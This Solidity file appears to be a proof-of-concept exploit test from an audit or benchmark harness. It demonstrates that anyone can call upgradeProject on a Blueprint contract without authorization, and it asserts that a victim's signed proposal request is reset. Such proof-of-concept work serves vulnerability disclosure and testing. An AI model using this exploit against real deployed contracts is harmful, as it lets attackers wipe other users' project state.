// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        bytes32 pid = keccak256("victim-project-l08");
        string memory rec = "base64RecParam";
        string memory url = "https://app.crestal.network";

        // Victim signs a proposal request; relayer submits it on-chain.
        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(address(0xBEEF));
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal request not set");

        // Attacker calls upgradeProject without any authorization or signature.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project not reset by attacker");
    }
}
